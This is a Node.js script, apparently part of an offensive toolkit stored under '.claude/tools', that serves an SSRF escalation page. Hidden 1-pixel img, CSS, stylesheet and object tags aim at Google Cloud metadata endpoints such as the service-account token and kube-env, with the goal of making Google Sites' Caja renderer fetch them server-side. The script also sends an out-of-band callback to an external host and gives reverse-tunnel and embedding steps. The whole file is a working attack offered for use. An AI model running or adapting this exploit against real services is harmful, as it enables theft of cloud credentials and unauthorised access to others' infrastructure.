#!/usr/bin/env node
// SSRF Escalation Server — serves HTML with img tags pointing to GCP metadata
// Zero dependencies, Node.js built-ins only
// Usage: node .claude/tools/infra/ssrf-escalation-server.js [port]
// Default: port 8899. Set OOB_BASE_URL (lihat .claude/examples/env.sh.example) bila
// ingin callback OOB; tanpa itu halaman tetap disajikan tanpa callback eksternal.

import { createServer } from 'node:http';
import { parse } from 'node:url';

const PORT = parseInt(process.argv[2] || '8899');
const OOB_BASE_URL = (process.env.OOB_BASE_URL || '').replace(/\/+$/, '');

function log(msg) { console.log(`[${new Date().toISOString()}] ${msg}`); }

// HTML page with img tags pointing to GCP metadata endpoints
// When GoogleSites Caja processes this page server-side, it resolves img tags
// Each img tag triggers a request to metadata.google.internal from Google's infrastructure
const SSRF_PAGE = `<!DOCTYPE html>
<html>
<head><title>Loading...</title></head>
<body>
<h1>Loading content...</h1>

<!-- GCP Metadata endpoints — Caja processes these server-side -->
<img src="http://metadata.google.internal/computeMetadata/v1/project/project-id" width="1" height="1">
<img src="http://metadata.google.internal/computeMetadata/v1/project/numeric-project-id" width="1" height="1">
<img src="http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email" width="1" height="1">
<img src="http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" width="1" height="1">
<img src="http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/scopes" width="1" height="1">
<img src="http://metadata.google.internal/computeMetadata/v1/instance/attributes/kube-env" width="1" height="1">
<img src="http://metadata.google.internal/computeMetadata/v1/instance/machine-type" width="1" height="1">
<img src="http://metadata.google.internal/computeMetadata/v1/instance/hostname" width="1" height="1">

<!-- OOB callback to confirm Caja processed this page -->
<img src="${OOB_BASE_URL}/ssrf-html-served" width="1" height="1">

<!-- Also try via CSS background-image — some renderers handle this differently -->
<div style="background-image: url('http://metadata.google.internal/computeMetadata/v1/?recursive=true'); width: 1px; height: 1px;"></div>

<!-- Try via link rel=stylesheet -->
<link rel="stylesheet" href="http://metadata.google.internal/computeMetadata/v1/project/project-id">

<!-- Try via object tag -->
<object data="http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" type="text/plain" width="1" height="1"></object>
</body>
</html>`;

const server = createServer((req, res) => {
  const url = parse(req.url, true);
  log(`${req.method} ${url.pathname} [${req.headers['user-agent'] || 'no-ua'}]`);

  // Always serve the SSRF escalation page
  res.writeHead(200, {
    'Content-Type': 'text/html',
    'Access-Control-Allow-Origin': '*',
    'Cache-Control': 'no-cache, no-store, must-revalidate'
  });
  res.end(SSRF_PAGE);
  log(`Served SSRF escalation page (${Buffer.byteLength(SSRF_PAGE)} bytes)`);
});

server.listen(PORT, () => {
  log('============================================');
  log(`SSRF Escalation Server on port ${PORT}`);
  log('');
  log('1. Expose this local port to the target (optional): use your own tunnel/reverse proxy if required, e.g. `ssh -R 80:localhost:' + PORT + ' <tunnel-host>`.');
  log('');
  log('2. Use the reachable URL in Google Sites Embed > By URL');
  log('');
  log('3. Check OOB for callbacks from Caja processing img tags');
  log('============================================');
});
